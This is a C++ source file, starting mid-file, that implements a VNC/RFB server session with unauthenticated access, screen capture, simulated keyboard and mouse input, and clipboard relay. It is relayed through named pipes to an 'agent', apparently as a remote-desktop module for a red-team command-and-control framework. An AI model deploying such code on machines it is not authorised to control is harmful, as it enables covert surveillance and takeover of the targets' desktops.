                    (void)interrupted("The viewer disconnected before the desktop session ended.");
                    return false;
                }
                ReadOutcome result = ReadOutcome::Failed;
                switch (messageType)
                {
                case 0u: result = setPixelFormat(); break;
                case 2u: result = setEncodings(); break;
                case 3u: result = updateRequest(); break;
                case 4u: result = keyEvent(); break;
                case 5u: result = pointerEvent(); break;
                case 6u: result = clipboardEvent(); break;
                default: return fail("The viewer sent an unsupported RFB client message.");
                }
                if (result == ReadOutcome::Detached)
                    return true;
                if (result == ReadOutcome::Stopped)
                    break;
                if (result != ReadOutcome::Ok)
                {
                    if (error_[0] == '\0')
                        (void)fail("The RFB viewer protocol stream failed.");
                    return false;
                }
                publishInputNotice();
            }
            if (!reader_.attached())
                return true;
            if (queue_.gracefulStopRequested())
                return true;
            if (queue_.stopRequested())
                return false;
            if (queue_.failed())
                return fail("The agent relay failed during the desktop session.");
            return fail("The agent connection closed during the desktop session.");
        }

        bool releaseInputs() noexcept
        {
            return surface_.releaseInputs();
        }

    private:
        bool fail(const char* text) noexcept
        {
            copyText(error_, sizeof(error_), text);
            return false;
        }

        // Classifies a stream interruption: Stopped for a Tuoni stop or a relayed
        // shutdown, Failed with a recorded reason for every other cause.
        ReadOutcome interrupted(const char* text) noexcept
        {
            if (queue_.stopRequested() || queue_.gracefulStopRequested())
                return ReadOutcome::Stopped;
            if (queue_.failed())
                text = "The agent relay failed during the desktop session.";
            (void)fail(text);
            return ReadOutcome::Failed;
        }

        // Reads the fixed-size body of a client message the loop already
        // dispatches, mapping any interruption through interrupted().
        ReadOutcome bodyRead(std::uint8_t* output, std::size_t requested, const char* text) noexcept
        {
            const ReadOutcome outcome = reader_.read(output, requested, INFINITE);
            if (outcome == ReadOutcome::Ok || outcome == ReadOutcome::Detached
                || outcome == ReadOutcome::Stopped)
                return outcome;
            return interrupted(text);
        }

        bool handshake() noexcept
        {
            static const std::uint8_t protocolVersion[12] = {
                0x52u, 0x46u, 0x42u, 0x20u, 0x30u, 0x30u, 0x33u, 0x2eu, 0x30u, 0x30u, 0x38u, 0x0au};
            std::uint8_t clientVersion[12]{};
            if (!writer_.write(protocolVersion, sizeof(protocolVersion)) || !writer_.flush())
                return fail("The RFB protocol version could not be relayed.");
            if (reader_.read(clientVersion, sizeof(clientVersion), INFINITE) != ReadOutcome::Ok)
                return handshakeInterrupted("The viewer did not answer the RFB handshake.");
            if (std::memcmp(clientVersion, protocolVersion, sizeof(protocolVersion)) != 0)
                return fail("The viewer did not negotiate the required RFB 3.8 profile.");

            const std::uint8_t securityTypes[2] = {1u, 1u};
            std::uint8_t selected = 0u;
            const std::uint8_t success[4] = {0u, 0u, 0u, 0u};
            std::uint8_t shared = 0u;
            if (!writer_.write(securityTypes, sizeof(securityTypes)) || !writer_.flush())
                return fail("The RFB security types could not be relayed.");
            if (reader_.read(&selected, 1u, INFINITE) != ReadOutcome::Ok)
                return handshakeInterrupted("The viewer did not select an RFB security type.");
            if (selected != 1u)
                return fail("The viewer did not accept the required RFB None security type.");
            if (!writer_.write(success, sizeof(success)) || !writer_.flush())
                return fail("The RFB security result could not be relayed.");
            if (reader_.read(&shared, 1u, INFINITE) != ReadOutcome::Ok)
                return handshakeInterrupted("The viewer did not send the RFB ClientInit message.");

            static const std::uint8_t name[] = {
                0x43u, 0x75u, 0x72u, 0x72u, 0x65u, 0x6eu, 0x74u, 0x20u,
                0x75u, 0x73u, 0x65u, 0x72u, 0x20u, 0x64u, 0x65u, 0x73u, 0x6bu, 0x74u, 0x6fu, 0x70u};
            std::uint8_t serverInit[24]{};
            writeBig16(serverInit, surface_.width());
            writeBig16(serverInit + 2u, surface_.height());
            encodePixelFormat(format_, serverInit + 4u);
            writeBig32(serverInit + 20u, static_cast<std::uint32_t>(sizeof(name)));
            if (!writer_.write(serverInit, sizeof(serverInit))
                || !writer_.write(name, sizeof(name)) || !writer_.flush())
                return fail("The RFB ServerInit message could not be relayed.");
            return true;
        }

        // True when the interruption is a stop or shutdown, so the caller lets the
        // main loop condition end the session without reporting a viewer error.
        bool handshakeInterrupted(const char* text) noexcept
        {
            return interrupted(text) == ReadOutcome::Stopped;
        }

        static void encodePixelFormat(const PixelFormat& format, std::uint8_t* bytes) noexcept
        {
            bytes[0] = format.bitsPerPixel;
            bytes[1] = format.depth;
            bytes[2] = format.bigEndian ? 1u : 0u;
            bytes[3] = 1u;
            writeBig16(bytes + 4u, format.redMax);
            writeBig16(bytes + 6u, format.greenMax);
            writeBig16(bytes + 8u, format.blueMax);
            bytes[10] = format.redShift;
            bytes[11] = format.greenShift;
            bytes[12] = format.blueShift;
        }

        ReadOutcome setPixelFormat() noexcept
        {
            std::uint8_t message[19]{};
            const ReadOutcome outcome = bodyRead(message, sizeof(message),
                "The viewer disconnected during SetPixelFormat.");
            if (outcome != ReadOutcome::Ok)
                return outcome;
            PixelFormat candidate{};
            if (message[0] != 0u || message[1] != 0u || message[2] != 0u
                || !candidate.decode(message + 3u))
            {
                (void)fail("The viewer requested an invalid RFB pixel format.");
                return ReadOutcome::Failed;
            }
            format_ = candidate;
            // Be conservative after a format change: resend every tile.
            std::memset(validTiles_, 0, static_cast<std::size_t>(tileColumns_) * tileRows_);
            return ReadOutcome::Ok;
        }

        ReadOutcome setEncodings() noexcept
        {
            std::uint8_t header[3]{};
            ReadOutcome outcome = bodyRead(header, sizeof(header),
                "The viewer disconnected during SetEncodings.");
            if (outcome != ReadOutcome::Ok)
                return outcome;
            const std::uint16_t count = readBig16(header + 1u);
            if (header[0] != 0u || count > 1024u)
            {
                (void)fail("The viewer sent an invalid SetEncodings message.");
                return ReadOutcome::Failed;
            }
            std::uint8_t encoding[4]{};
            rawAllowed_ = false;
            desktopSizeAllowed_ = false;
            for (std::uint16_t index = 0u; index < count; ++index)
            {
                outcome = bodyRead(encoding, sizeof(encoding),
                    "The viewer disconnected during SetEncodings.");
                if (outcome != ReadOutcome::Ok)
                    return outcome;
                const std::uint32_t value = readBig32(encoding);
                if (value == 0u)
                    rawAllowed_ = true;
                else if (value == DesktopSizeEncoding || value == ExtendedDesktopSizeEncoding)
                    desktopSizeAllowed_ = true;
            }
            return ReadOutcome::Ok;
        }

        // FramebufferUpdateRequest: remembered, not answered inline. The frame is
        // captured after queued input is applied, so the viewer sees the result of
        // its own click instead of a picture taken before it.
        ReadOutcome updateRequest() noexcept
        {
            std::uint8_t request[9]{};
            const ReadOutcome outcome = bodyRead(request, sizeof(request),
                "The viewer disconnected during FramebufferUpdateRequest.");
            if (outcome != ReadOutcome::Ok)
                return outcome;
            if (request[0] > 1u)
            {
                (void)fail("The viewer sent an invalid FramebufferUpdateRequest.");
                return ReadOutcome::Failed;
            }
            queueRequest(readBig16(request + 1u), readBig16(request + 3u),
                readBig16(request + 5u), readBig16(request + 7u), request[0] != 0u);
            return sendPendingFrames();
        }

        ReadOutcome keyEvent() noexcept
        {
            std::uint8_t event[7]{};
            const ReadOutcome outcome = bodyRead(event, sizeof(event),
                "The viewer disconnected during KeyEvent.");
            if (outcome != ReadOutcome::Ok)
                return outcome;
            if (event[0] > 1u || event[1] != 0u || event[2] != 0u)
            {
                (void)fail("The viewer sent an invalid RFB key event.");
                return ReadOutcome::Failed;
            }
            applyKey(event[0] != 0u, readBig32(event + 3u));
            return ReadOutcome::Ok;
        }

        ReadOutcome pointerEvent() noexcept
        {
            std::uint8_t event[5]{};
            const ReadOutcome outcome = bodyRead(event, sizeof(event),
                "The viewer disconnected during PointerEvent.");
            if (outcome != ReadOutcome::Ok)
                return outcome;
            applyPointer(event);
            return ReadOutcome::Ok;
        }

        ReadOutcome clipboardEvent() noexcept
        {
            std::uint8_t header[7]{};
            ReadOutcome outcome = bodyRead(header, sizeof(header),
                "The viewer disconnected during ClientCutText.");
            if (outcome != ReadOutcome::Ok)
                return outcome;
            if (header[0] != 0u || header[1] != 0u || header[2] != 0u)
            {
                (void)fail("The viewer sent an invalid ClientCutText message.");
                return ReadOutcome::Failed;
            }
            const std::uint32_t length = readBig32(header + 3u);
            if (length > MaximumRelayPayload)
            {
                (void)fail("The viewer clipboard text exceeds the relay bound.");
                return ReadOutcome::Failed;
            }
            std::vector<std::uint8_t> text;
            if (length != 0u)
            {
                try
                {
                    text.resize(length);
                }
                catch (...)
                {
                    (void)fail("Memory for the viewer clipboard text could not be allocated.");
                    return ReadOutcome::Failed;
                }
                outcome = bodyRead(text.data(), text.size(),
                    "The viewer disconnected during ClientCutText.");
            }
            if (outcome != ReadOutcome::Ok)
                return outcome;
            // A busy target clipboard drops this text only; the desktop session
            // itself is unaffected.
            if (configuration_.inputEnabled && configuration_.clipboardEnabled
                && !surface_.setClipboard(text.empty() ? nullptr : text.data(), text.size()))
            {
                (void)SendVncNotice(pipe_, "The target clipboard could not be updated.");
            }
            return ReadOutcome::Ok;
        }

        void applyKey(bool down, std::uint32_t keysym) noexcept
        {
            // An unsupported keysym or a refused SendInput drops only this event.
            if (configuration_.inputEnabled)
                (void)surface_.setKey(keysym, down);
        }

        // `message` is mask, x and y (five bytes). Moves that queued up with the
        // same button mask collapse into the newest position, so a burst relayed
        // between two frames becomes one cursor jump; button transitions keep
        // their exact coordinates.
        void applyPointer(std::uint8_t* message) noexcept
        {
            if (!configuration_.inputEnabled)
                return;
            for (unsigned guard = 0u; guard < 4096u; ++guard)
            {
                std::uint8_t next[6]{};
                if (!reader_.peek(next, sizeof(next)) || next[0] != 5u || next[1] != message[0])
                    break;
                std::memcpy(message, next + 1u, 5u);
                reader_.consume(sizeof(next));
            }
            (void)surface_.setPointer(readBig16(message + 1u), readBig16(message + 3u), message[0]);
        }

        // Handles one complete input message that was buffered while a frame was
        // being sent. Other client messages wait for the ordered main loop.
        bool applyMessage(std::uint8_t* message, std::size_t length) noexcept
        {
            switch (message[0])
            {
            case 3u:
                if (length != 10u || message[1] > 1u)
                {
                    (void)fail("The viewer sent an invalid FramebufferUpdateRequest.");
                    return false;
                }
                queueRequest(readBig16(message + 2u), readBig16(message + 4u),
                    readBig16(message + 6u), readBig16(message + 8u), message[1] != 0u);
                return true;
            case 4u:
                if (length != 8u || message[1] > 1u || message[2] != 0u || message[3] != 0u)
                {
                    (void)fail("The viewer sent an invalid RFB key event.");
                    return false;
                }
                applyKey(message[1] != 0u, readBig32(message + 4u));
                return true;
            default:
                if (length != 6u)
                    return fail("The viewer pointer event has an invalid length.");
                applyPointer(message + 1u);
                return true;
            }
        }

        // Applies viewer input that is already queued without waiting, so clicks
        // are not delayed behind the frame currently being relayed. Returns false
        // only when the viewer stream itself failed.
        bool pumpInput() noexcept
        {
            for (unsigned guard = 0u; guard < 1024u; ++guard)
            {
                if (queue_.stopRequested() || queue_.gracefulStopRequested()
                    || queue_.failed() || !pipe_.IsActive())
                    return true;
                std::uint8_t message[10]{};
                if (!reader_.peek(message, 1u))
                {
                    if (reader_.failed())
                        return fail("The viewer input stream exceeded its bound.");
                    return true;
                }
                std::size_t length = 0u;
                switch (message[0])
                {
                case 3u: length = 10u; break;
                case 4u: length = 8u; break;
                case 5u: length = 6u; break;
                default:
                    return true;
                }
                if (!reader_.peek(message, length))
                {
                    if (reader_.failed())
                        return fail("The viewer input stream exceeded its bound.");
                    return true;
                }
                reader_.consume(length);
                if (!applyMessage(message, length))
                    return false;
            }
            return true;
        }

        void publishInputNotice() noexcept
        {
            if (inputNoticeSent_ || !surface_.takeInputRejected())
                return;
            inputNoticeSent_ = true;
            (void)SendVncNotice(pipe_, "The target refused simulated input: an elevated"
                " or secure window owns the foreground.");
        }

        // ServerCutText: the viewer's clipboard box follows the target clipboard.
        bool pollClipboard() noexcept
        {
            if (!configuration_.clipboardEnabled || !surface_.clipboardChanged())
                return true;
            if (!surface_.readClipboard(clipboardText_) || clipboardText_.empty())
                return true;
            std::uint8_t header[8]{};
            header[0] = 3u;
            writeBig32(header + 4u, static_cast<std::uint32_t>(clipboardText_.size()));
            const bool sent = writer_.write(header, sizeof(header))
                && writer_.write(clipboardText_.data(), clipboardText_.size())
                && writer_.flush();
            // A stop or shutdown refusal is classified by the caller's loop.
            if (!sent && !queue_.stopRequested() && !queue_.gracefulStopRequested())
                return fail("The target clipboard update could not be relayed.");
            return true;
        }

        void queueRequest(
            std::uint16_t x,
            std::uint16_t y,
            std::uint16_t width,
            std::uint16_t height,
            bool incremental) noexcept
        {
            if (x > surface_.width() || y > surface_.height())
                return;
            width = static_cast<std::uint16_t>((std::min)(
                static_cast<std::uint32_t>(width),
                static_cast<std::uint32_t>(surface_.width() - x)));
            height = static_cast<std::uint16_t>((std::min)(
                static_cast<std::uint32_t>(height),
                static_cast<std::uint32_t>(surface_.height() - y)));
            if (!updateQueued_)
            {
                requestX_ = x;
                requestY_ = y;
                requestWidth_ = width;
                requestHeight_ = height;
                requestIncremental_ = incremental;
                updateQueued_ = true;
                return;
            }
            // Requests that queued up during a frame merge into one bounding box;
            // it stays incremental only when every merged request was.
            const std::uint32_t right = (std::max)(
                static_cast<std::uint32_t>(x) + width,
                static_cast<std::uint32_t>(requestX_) + requestWidth_);
            const std::uint32_t bottom = (std::max)(
                static_cast<std::uint32_t>(y) + height,
                static_cast<std::uint32_t>(requestY_) + requestHeight_);
            requestX_ = (std::min)(x, requestX_);
            requestY_ = (std::min)(y, requestY_);
            requestWidth_ = static_cast<std::uint16_t>(right - requestX_);
            requestHeight_ = static_cast<std::uint16_t>(bottom - requestY_);
            requestIncremental_ = requestIncremental_ && incremental;
        }

        // Sends one frame per outstanding update request, applying input that
        // arrived meanwhile between frames.
        ReadOutcome sendPendingFrames() noexcept
        {
            for (unsigned guard = 0u; guard < 64u && updateQueued_; ++guard)
            {
                if (queue_.stopRequested() || queue_.gracefulStopRequested()
                    || queue_.failed() || !pipe_.IsActive())
                    break;
                if (!sendOneFrame())
                    return ReadOutcome::Failed;
                publishInputNotice();
            }
            if (queue_.stopRequested() || queue_.gracefulStopRequested()
                || queue_.failed() || !pipe_.IsActive())
                return interrupted("The agent connection closed during the desktop session.");
            return ReadOutcome::Ok;
        }

        bool sendOneFrame() noexcept
        {
            const ULONGLONG interval = 1000ull / configuration_.maxFps;
            // Frame pacing keeps applying viewer input instead of sleeping through it.
            while (lastFrame_ != 0ull)
            {
                const ULONGLONG elapsed = GetTickCount64() - lastFrame_;
                if (elapsed >= interval)
                    break;
                Sleep(static_cast<DWORD>((std::min)(interval - elapsed, static_cast<ULONGLONG>(10u))));
                if (!pumpInput())
                    return false;
                if (queue_.stopRequested() || queue_.gracefulStopRequested()
                    || queue_.failed() || !pipe_.IsActive())
                    return true; // sendPendingFrames classifies the relay state.
            }
            updateQueued_ = false;
            // Monitor, resolution and RDP changes are picked up before each frame.
            const LocalSurface::Geometry geometry = surface_.refresh();
            if (geometry == LocalSurface::Geometry::Failed)
                return fail(surface_.error());
            if (geometry == LocalSurface::Geometry::Changed && !sendDesktopResize())
                return false;
            if (!surface_.capture())
                return fail(surface_.error());
            lastFrame_ = GetTickCount64();
            return sendFramebuffer(requestIncremental_, requestX_, requestY_,
                requestWidth_, requestHeight_);
        }

        bool sendDesktopResize() noexcept
        {
            if (!desktopSizeAllowed_)
                return fail("The desktop size changed but this viewer does not accept resize updates.");
            std::uint8_t update[16]{};
            writeBig16(update + 2u, 1u);
            writeBig16(update + 8u, surface_.width());
            writeBig16(update + 10u, surface_.height());
            writeBig32(update + 12u, DesktopSizeEncoding);
            if (!writer_.write(update, sizeof(update)) || !writer_.flush())
                return fail("The desktop resize update could not be relayed.");
            if (!resetBuffers())
                return fail("Memory for the resized desktop frame could not be allocated.");
            // The resized framebuffer has no baseline: send it in full next.
            requestX_ = 0u;
            requestY_ = 0u;
            requestWidth_ = surface_.width();
            requestHeight_ = surface_.height();
            requestIncremental_ = false;
            lastFrame_ = 0ull;
            return true;
        }

        bool resetBuffers() noexcept
        {
            const std::size_t pixels =
                static_cast<std::size_t>(surface_.width()) * surface_.height();
            if (pixels == 0u || pixels > MaximumFramebufferPixels)
                return false;
            const std::uint16_t columns = static_cast<std::uint16_t>(
                (static_cast<std::uint32_t>(surface_.width()) + TileSize - 1u) / TileSize);
            const std::uint16_t rows = static_cast<std::uint16_t>(
                (static_cast<std::uint32_t>(surface_.height()) + TileSize - 1u) / TileSize);
            const std::size_t tileCount = static_cast<std::size_t>(columns) * rows;
            if (tileCount == 0u || tileCount > 65535u)
                return false;
            std::uint8_t* previous = static_cast<std::uint8_t*>(
                HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, pixels * 4u));
            std::uint8_t* valid = static_cast<std::uint8_t*>(
                HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, tileCount));
            Rectangle* rectangles = static_cast<Rectangle*>(
                HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, tileCount * sizeof(Rectangle)));
            std::uint8_t* row = static_cast<std::uint8_t*>(HeapAlloc(GetProcessHeap(), 0u,
                static_cast<std::size_t>(surface_.width()) * 4u));
            if (previous == nullptr || valid == nullptr || rectangles == nullptr || row == nullptr)
            {
                if (previous != nullptr)
                    (void)HeapFree(GetProcessHeap(), 0u, previous);
                if (valid != nullptr)
                    (void)HeapFree(GetProcessHeap(), 0u, valid);
                if (rectangles != nullptr)
                    (void)HeapFree(GetProcessHeap(), 0u, rectangles);
                if (row != nullptr)
                    (void)HeapFree(GetProcessHeap(), 0u, row);
                return false;
            }
            releaseBuffers();
            previous_ = previous;
            validTiles_ = valid;
            rectangles_ = rectangles;
            row_ = row;
            frameBytes_ = pixels * 4u;
            tileColumns_ = columns;
            tileRows_ = rows;
            return true;
        }

        void releaseBuffers() noexcept
        {
            if (previous_ != nullptr)
                (void)HeapFree(GetProcessHeap(), 0u, previous_);
            if (validTiles_ != nullptr)
                (void)HeapFree(GetProcessHeap(), 0u, validTiles_);
            if (rectangles_ != nullptr)
                (void)HeapFree(GetProcessHeap(), 0u, rectangles_);
            if (row_ != nullptr)
                (void)HeapFree(GetProcessHeap(), 0u, row_);
            previous_ = nullptr;
            validTiles_ = nullptr;
            rectangles_ = nullptr;
            row_ = nullptr;
        }

        bool tileChanged(const Rectangle& rectangle, std::size_t tileIndex) const noexcept
        {
            if (validTiles_[tileIndex] == 0u)
                return true;
            const std::size_t stride = static_cast<std::size_t>(surface_.width()) * 4u;
            const std::uint8_t* current = surface_.pixels()
                + (static_cast<std::size_t>(rectangle.y) * surface_.width() + rectangle.x) * 4u;
            const std::uint8_t* previous = previous_
                + (static_cast<std::size_t>(rectangle.y) * surface_.width() + rectangle.x) * 4u;
            const std::size_t rowBytes = static_cast<std::size_t>(rectangle.width) * 4u;
            for (std::uint16_t row = 0u; row < rectangle.height; ++row)
            {
                if (std::memcmp(current, previous, rowBytes) != 0)
                    return true;
                current += stride;
                previous += stride;
            }
            return false;
        }

        // The writer refuses once the relay stops or shuts down; only a live relay
        // turning a frame away is a failure.
        bool frameWriteFailed() noexcept
        {
            if (queue_.stopRequested() || queue_.gracefulStopRequested())
                return false;
            return fail("The desktop frame could not be relayed.");
        }

        bool sendFramebuffer(
            bool incremental,
            std::uint16_t x,
            std::uint16_t y,
            std::uint16_t width,
            std::uint16_t height) noexcept
        {
            if (!rawAllowed_)
                return fail("The viewer did not negotiate the Raw encoding.");
            std::size_t rectangleCount = 0u;
            if (width != 0u && height != 0u)
            {
                if (!incremental)
                    rectangles_[rectangleCount++] = Rectangle{x, y, width, height};
                else
                {
                    const std::uint16_t firstColumn = static_cast<std::uint16_t>(x / TileSize);
                    const std::uint16_t firstRow = static_cast<std::uint16_t>(y / TileSize);
                    const std::uint16_t lastColumn = static_cast<std::uint16_t>(
                        (static_cast<std::uint32_t>(x) + width - 1u) / TileSize);
                    const std::uint16_t lastRow = static_cast<std::uint16_t>(
                        (static_cast<std::uint32_t>(y) + height - 1u) / TileSize);
                    for (std::uint16_t tileY = firstRow; tileY <= lastRow; ++tileY)
                    {
                        for (std::uint16_t tileX = firstColumn; tileX <= lastColumn; ++tileX)
                        {
                            const std::uint16_t tileLeft = static_cast<std::uint16_t>(tileX * TileSize);
                            const std::uint16_t tileTop = static_cast<std::uint16_t>(tileY * TileSize);
                            const std::uint16_t left = (std::max)(x, tileLeft);
                            const std::uint16_t top = (std::max)(y, tileTop);
                            const std::uint16_t right = static_cast<std::uint16_t>((std::min)(
                                static_cast<std::uint32_t>(x) + width,
                                static_cast<std::uint32_t>(tileLeft) + TileSize));
                            const std::uint16_t bottom = static_cast<std::uint16_t>((std::min)(
                                static_cast<std::uint32_t>(y) + height,
                                static_cast<std::uint32_t>(tileTop) + TileSize));
                            Rectangle rectangle{left, top,
                                static_cast<std::uint16_t>(right - left),
                                static_cast<std::uint16_t>(bottom - top)};
                            const std::size_t index = static_cast<std::size_t>(tileY) * tileColumns_ + tileX;
                            if (tileChanged(rectangle, index))
                                rectangles_[rectangleCount++] = rectangle;
                        }
                    }
                }
            }
            if (rectangleCount > 65535u)
                return fail("Too many desktop regions changed in one frame.");
            std::uint8_t header[4]{};
            writeBig16(header + 2u, static_cast<std::uint16_t>(rectangleCount));
            if (!writer_.write(header, sizeof(header)))
                return frameWriteFailed();
            for (std::size_t index = 0u; index < rectangleCount; ++index)
            {
                if (!sendRectangle(rectangles_[index]))
                    return false;
                // Viewer input queued behind this frame is applied right here.
                if (!pumpInput())
                    return false;
            }
            if (!writer_.flush())
                return frameWriteFailed();
            for (std::size_t index = 0u; index < rectangleCount; ++index)
                saveRectangle(rectangles_[index]);
            return true;
        }

        bool sendRectangle(const Rectangle& rectangle) noexcept
        {
            std::uint8_t header[12]{};
            writeBig16(header, rectangle.x);
            writeBig16(header + 2u, rectangle.y);
            writeBig16(header + 4u, rectangle.width);
            writeBig16(header + 6u, rectangle.height);
            writeBig32(header + 8u, 0u);
            if (!writer_.write(header, sizeof(header)))
                return frameWriteFailed();
            const std::size_t stride = static_cast<std::size_t>(surface_.width()) * 4u;
            const std::size_t outputBytes = static_cast<std::size_t>(rectangle.width)
                * format_.bytesPerPixel();
            const std::uint8_t* source = surface_.pixels()
                + (static_cast<std::size_t>(rectangle.y) * surface_.width() + rectangle.x) * 4u;
            for (std::uint16_t y = 0u; y < rectangle.height; ++y)
            {
                for (std::uint16_t x = 0u; x < rectangle.width; ++x)
                    format_.emit(source + static_cast<std::size_t>(x) * 4u,
                        row_ + static_cast<std::size_t>(x) * format_.bytesPerPixel());
                if (!writer_.write(row_, outputBytes))
                    return frameWriteFailed();
                source += stride;
                // A tall rectangle spans several relay records; keep input live.
                if ((y & 7u) == 7u && !pumpInput())
                    return false;
            }
            return true;
        }

        void saveRectangle(const Rectangle& rectangle) noexcept
        {
            const std::size_t stride = static_cast<std::size_t>(surface_.width()) * 4u;
            const std::size_t rowBytes = static_cast<std::size_t>(rectangle.width) * 4u;
            const std::uint8_t* source = surface_.pixels()
                + (static_cast<std::size_t>(rectangle.y) * surface_.width() + rectangle.x) * 4u;
            std::uint8_t* destination = previous_
                + (static_cast<std::size_t>(rectangle.y) * surface_.width() + rectangle.x) * 4u;
            for (std::uint16_t y = 0u; y < rectangle.height; ++y)
            {
                std::memcpy(destination, source, rowBytes);
                source += stride;
                destination += stride;
            }
            const std::uint16_t firstColumn = static_cast<std::uint16_t>(rectangle.x / TileSize);
            const std::uint16_t firstRow = static_cast<std::uint16_t>(rectangle.y / TileSize);
            const std::uint16_t lastColumn = static_cast<std::uint16_t>(
                (static_cast<std::uint32_t>(rectangle.x) + rectangle.width - 1u) / TileSize);
            const std::uint16_t lastRow = static_cast<std::uint16_t>(
                (static_cast<std::uint32_t>(rectangle.y) + rectangle.height - 1u) / TileSize);
            for (std::uint16_t tileY = firstRow; tileY <= lastRow; ++tileY)
            {
                for (std::uint16_t tileX = firstColumn; tileX <= lastColumn; ++tileX)
                {
                    const std::uint16_t tileLeft = static_cast<std::uint16_t>(tileX * TileSize);
                    const std::uint16_t tileTop = static_cast<std::uint16_t>(tileY * TileSize);
                    const std::uint16_t tileRight = static_cast<std::uint16_t>((std::min)(
                        static_cast<std::uint32_t>(surface_.width()),
                        static_cast<std::uint32_t>(tileLeft) + TileSize));
                    const std::uint16_t tileBottom = static_cast<std::uint16_t>((std::min)(
                        static_cast<std::uint32_t>(surface_.height()),
                        static_cast<std::uint32_t>(tileTop) + TileSize));
                    if (rectangle.x <= tileLeft && rectangle.y <= tileTop
                        && static_cast<std::uint32_t>(rectangle.x) + rectangle.width >= tileRight
                        && static_cast<std::uint32_t>(rectangle.y) + rectangle.height >= tileBottom)
                        validTiles_[static_cast<std::size_t>(tileY) * tileColumns_ + tileX] = 1u;
                }
            }
        }

        ExecUnitUtils::CommunicationNamedPipesCommand& pipe_;
        VncRelayQueue& queue_;
        VncRuntimeConfiguration configuration_;
        ViewerReader reader_;
        ViewerWriter writer_;
        PixelFormat format_;
        LocalSurface surface_;
        std::uint8_t* previous_;
        std::uint8_t* validTiles_;
        Rectangle* rectangles_;
        std::uint8_t* row_;
        std::size_t frameBytes_;
        std::uint16_t tileColumns_;
        std::uint16_t tileRows_;
        bool rawAllowed_;
        bool desktopSizeAllowed_;
        bool updateQueued_;
        std::uint16_t requestX_;
        std::uint16_t requestY_;
        std::uint16_t requestWidth_;
        std::uint16_t requestHeight_;
        bool requestIncremental_;
        ULONGLONG lastFrame_;
        bool inputNoticeSent_;
        std::vector<std::uint8_t> clipboardText_;
        char error_[MaximumDiagnostic];

        RfbSession(const RfbSession&) = delete;
        RfbSession& operator=(const RfbSession&) = delete;
    };
}

bool VncInteractiveDesktopAvailable(char* reason, std::size_t reasonCapacity) noexcept
{
    return interactiveDesktop(reason, reasonCapacity);
}

bool RunVncRuntime(
    ExecUnitUtils::CommunicationNamedPipesCommand& pipe,
    VncRelayQueue& queue,
    const VncRuntimeConfiguration& configuration,
    char* diagnostic,
    std::size_t diagnosticCapacity) noexcept
{
    copyText(diagnostic, diagnosticCapacity, "");
    while (!queue.stopRequested() && !queue.failed() && pipe.IsActive())
    {
        if (queue.gracefulStopRequested())
            return true;

        bool attached = false;
        while (!attached && !queue.stopRequested() && !queue.failed()
            && !queue.gracefulStopRequested() && pipe.IsActive())
        {
            VncRelayQueue::Record record{};
            if (!queue.wait(record, PollSlice))
                continue;
            if (record.type == RelayAttach && record.length == 0u)
                attached = true;
            else
            {
                queue.release(record);
                copyText(diagnostic, diagnosticCapacity,
                    "The Java bridge relayed data before a viewer attached.");
                return false;
            }
            queue.release(record);
        }
        if (queue.gracefulStopRequested())
            return true;
        if (queue.stopRequested() || queue.failed() || !pipe.IsActive())
            return false;
        if (!attached)
            return false;

        bool cleanDetach = false;
        bool releasedInputs = false;
        {
            RfbSession session(pipe, queue, configuration);
            cleanDetach = session.run();
            releasedInputs = session.releaseInputs();
            if (!cleanDetach)
                copyText(diagnostic, diagnosticCapacity, session.error());
        }
        if (!releasedInputs)
        {
            queue.requestFailure();
            copyText(diagnostic, diagnosticCapacity,
                "Pressed target keys or mouse buttons could not be released.");
            return false;
        }
        if (queue.gracefulStopRequested())
            return true;
        if (queue.stopRequested() || queue.failed() || !pipe.IsActive())
            return false;
        if (!cleanDetach)
        {
            if (diagnostic != nullptr && diagnostic[0] == '\0')
                copyText(diagnostic, diagnosticCapacity, "The viewer session ended unexpectedly.");
            queue.requestFailure();
            return false;
        }
        if (!SendVncNotice(pipe, "Viewer detached; waiting for another viewer."))
        {
            copyText(diagnostic, diagnosticCapacity,
                "The detached-viewer notice could not be relayed.");
            return false;
        }
    }
    if (queue.gracefulStopRequested())
        return true;
    return false;
}
